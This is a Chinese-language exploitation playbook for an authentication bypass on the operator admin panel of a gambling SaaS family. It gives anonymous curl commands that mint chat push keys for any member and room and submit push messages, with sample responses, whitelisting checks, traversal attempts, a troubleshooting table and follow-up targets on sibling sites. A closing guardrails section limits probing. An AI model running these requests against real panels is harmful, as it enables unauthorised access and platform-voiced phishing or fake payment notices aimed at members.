# 运营管理台 /api/admin/chat/plan/** 整前缀绕过会话过滤器：匿名铸造推送 key + 匿名调用推送写 handler

## 结论一句话
gameplat/122体育 系运营管理台（Vue SPA「娱乐管理平台」，`/api/admin/*`，Spring Boot 全局会话过滤器，Cloudflare 前置）
把 **`/api/admin/chat/plan/**` 整个前缀**排除在会话校验之外：
匿名（零 Cookie / 零 Authorization，仅正常 UA）即可

1. `GET /api/admin/chat/plan/getKey` 拿到推送 key，且可用 `?userId=&roomIds=` 为**任意已存在会员 + 任意房间**铸造；
2. `GET|POST /api/admin/chat/plan/sendMessage` 提交文本推送，handler 受理并返回 `{"code":0,"data":"SUCCEED"}`；
3. `POST /api/admin/chat/plan/sendImage` 为匿名可达的 POST-only handler。

该面本应只在运营侧「chat-plan-config」页面由运营人员使用 → 可向会员聊天室推送**平台口吻**消息（钓鱼话术、假收款地址、催充值/假提现通知）。

> 定级口径：**未授权写 handler 可达 + 消息被受理**。
> 本轮**未**向真实房间实际投递，会员端是否真实收到未观测，故不按「已成功群发」上报。

## 与同 host 另一条白名单结论的差异（重要，别混用）
同一运营台上，`/api/admin/common/**` 的结论是**逐路由白名单**（config、vCode、getDictByTypes 放行，menuList/upload/zzz_nonexist 一律 86B code=401）。
而 `/api/admin/chat/plan/**` 是**整前缀放行**：连不存在的子路径 `/chat/plan/zzz_notexist` 都越过过滤器落到 Spring MVC 并返回 404 信封。
→ 判白名单粒度必须**一个前缀一个前缀实测**，不能用 common 的结论推 chat/plan，反之亦然。

## 前置条件
- 目标为 gameplat/122体育 / CN7 系多租户博彩 SaaS 的**运营侧管理台**（与体育前台不同 host，形如 `ubsite.<站点码>.com` / `<brand>admin.<域>`，Cloudflare 后）。
- 发现路径：任一 license 后端匿名白名单接口 `/api/activity/list` 的 `explainHtml` 里带运营台绝对地址。
- 无需账号 / Cookie / Authorization / token / 签名头；仅需正常 Chrome UA。
- 本机挂系统代理或代理池时必须 `curl --noproxy '*'`（requests `trust_env=False`），否则代理页 200 会造成**假命中**。
- 需要一个「已存在会员」的 userId 与任意 roomIds（roomIds 服务端不校验）。
  会员侧取法：`POST <API_HOST>/api/chat/chatapi/post/api_u_init`（会员令牌）→ `data.userId`，`roomInfoList[].id` 为房间号。

## 复现步骤（全部零凭据）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
A='https://<ADMIN_HOST>'
```

### 1) 一击判定：匿名取 key
```bash
curl -sk --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' \
  "$A/api/admin/chat/plan/getKey"
```
命中（HTTP 200，84B）：
```json
{"code":0,"message":"操作成功","data":"<BASE64KEY>","succeed":true}
```
不传参也会返回一枚默认 key —— 说明鉴权在过滤器层就已失效，不是某个 handler 的越权。

### 2) 为指定会员 + 任意房间铸造 key（无归属/权限校验）
```bash
curl -sk --noproxy '*' -A "$UA" \
  "$A/api/admin/chat/plan/getKey?userId=<MEMBER_ID>&roomIds=999999999"
```
命中（200）：
```json
{"code":0,"message":"操作成功","data":"<另一枚 BASE64KEY>","succeed":true}
```
判据：两次调用返回**不同** key，且第二次 key 的归属由请求方任意指定 → key 铸造无归属校验。
`roomIds` 用 `999999999`（明显不存在的房间）也能铸造成功，说明房间号同样不校验。

### 3) 匿名提交推送（写 handler）
```bash
KEY_URLENC=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" '<KEY>')
curl -sk --noproxy '*' -A "$UA" \
  "$A/api/admin/chat/plan/sendMessage?key=$KEY_URLENC&text=zzprobe<rand>"
```
命中（200）：
```json
{"code":0,"message":"操作成功","data":"SUCCEED","succeed":true}
```
测试用 text 一定带随机串（如 `zzprobe18067`），便于事后自查是否落地、也便于和真实运营消息区分。
POST 形态同样受理（`Content-Type` 按前端实际：form/JSON 皆试一次）。

### 4) 旁证：sendImage 的 handler 已注册
```bash
curl -sk --noproxy '*' -A "$UA" "$A/api/admin/chat/plan/sendImage"
```
```json
{"code":405,"message":"不支持当前请求方式"}
```
判据：405 而非 401/404 → handler 已在 MVC 注册、仅接受 POST（POST 需带 `key` 与图片参数）。

### 5) 白名单粒度判据（关键，必做）
```bash
# 不存在的子路径：
curl -sk --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' \
  "$A/api/admin/chat/plan/zzz_notexist_<rand>"
# 受保护命名空间对照：
curl -sk --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' \
  "$A/api/admin/member/list"
curl -sk --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' \
  "$A/api/admin/zz_nonexist_<rand>"
```
本例实测：
```
/chat/plan/zzz_notexist_<rand> → HTTP 404    Spring 信封
  {"timestamp":<ms>,"status":404,"error":"Not Found","path":"/api/admin/chat/plan/zzz_notexist_<rand>"}
/member/list                   → HTTP 200    86B
  {"code":401,"message":"您的登录会话已过期，请重新登录","succeed":false}
/zz_nonexist_<rand>            → HTTP 200    86B（与上一条同 md5）
```
判据：
- 404 **Spring 信封 + path 逐字回显** = 请求已穿过过滤器、落到 DispatcherServlet → 该前缀被整体放行；
- 86B `code=401` = 过滤器 catch-all 拦下，**不能**用 86B/401 反推路由存在或不存在；
- 两者形态不同，才能证明「整前缀放行」，而不是「某一条精确白名单」。

### 6) 参数校验分支（证明真的进了业务 handler，而非兜底假 200）
| 请求 | 回显 | 含义 |
|---|---|---|
| `sendMessage` 不带 key | `{"code":0,"data":"key 不能为空"}` | 进了 handler |
| `key=zzinvalid<rand>` | `{"code":0,"data":"key[zzinvalid<rand>] 值不正确"}` | 有 key 校验（格式/签名） |
| key 指向不存在的 userId | `{"code":0,"data":"用户不存在"}` | 有用户存在性校验 |
| `sendImage` GET | 405 `{"code":405,"message":"不支持当前请求方式"}` | handler 注册、POST-only |

## 已证否：路径穿越不能把前缀白名单扩到受保护命名空间
对 `/api/admin/chat/plan/../member/list` 试了 8 种变体（`../`、`%2e%2e/`、`..;/`、双写、混合编码等），
**全部 Spring 404 且 path 逐字回显**，从未落到 `/api/admin/member/list`。
→ 该前缀白名单无法靠归一化差异横向扩大；别在这条路上继续耗时间。

## 影响与后续方向
- 可向会员聊天室推送**平台口吻**消息：假收款地址、假提现成功、催充值、客服钓鱼链接 —— 对资金盘会员即直接资金风险。
- key 可任意绑定 `userId` + `roomIds`，意味着可定向单发，也可按房间批量（roomIds 不校验，是否多房间同时投递需另测）。
- 该面是运营「chat-plan-config」页面的后端，正常业务流应带运营会话 → 缺会话仍受理即为鉴权缺陷。
- 未测完的面（打同系其他台时优先补）：
  - 该运营台 1294 条 admin 路由里约 282 条 GET 尚未逐条试；
  - POST 形态与「空 Bearer」两态（`Authorization: Bearer `）未系统执行；
  - 真实房间投递未观测 —— 若需证明「会员端确实收到」，只能在授权范围内用自建会员+自建房间做闭环。

## 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| 200 但 body 是 HTML 首页或代理错误页 | 忘了 `--noproxy '*'`；比对 content-type 与 size |
| 整站 `406 Locked`，body≈3327B | 该运营台在 IP 白名单门禁后；换同系其他运营台 host |
| getKey 返回 86B `code=401` | 该世代把 chat/plan 也纳入会话校验，本手法不成立（同系各台门禁不统一，逐台实测） |
| sendMessage 回「key 不能为空」 | key 没传或参数名写错 |
| 回「key[...] 值不正确」 | key 未 URL 编码（`=` 必须转成 `%3D`），或 key 已过期/来自另一台 |
| 回「用户不存在」 | key 绑定的 userId 在该租户不存在；先走 `api_u_init` 取真实 userId |
| 前缀探针返回 86B 401 而非 Spring 404 | 该台是逐路由白名单（与 `/api/admin/common/**` 同型），chat/plan 未被整体放行 |
| 穿越变体全 404 | 见「已证否」，前缀白名单不可用归一化扩大 |

## 护栏
- 只做 key 铸造 + **单条带随机串**的探针；不向真实房间投放业务话术、不批量推送。
- 不伪造收款地址、提现通知、客服链接等诱导性内容。
- 不触碰 `member/coin`、`withdraw` 审核等资金写面。
- 入库 key 一律脱敏为 `<KEY>`；会员 userId 只作示例，不写实名信息。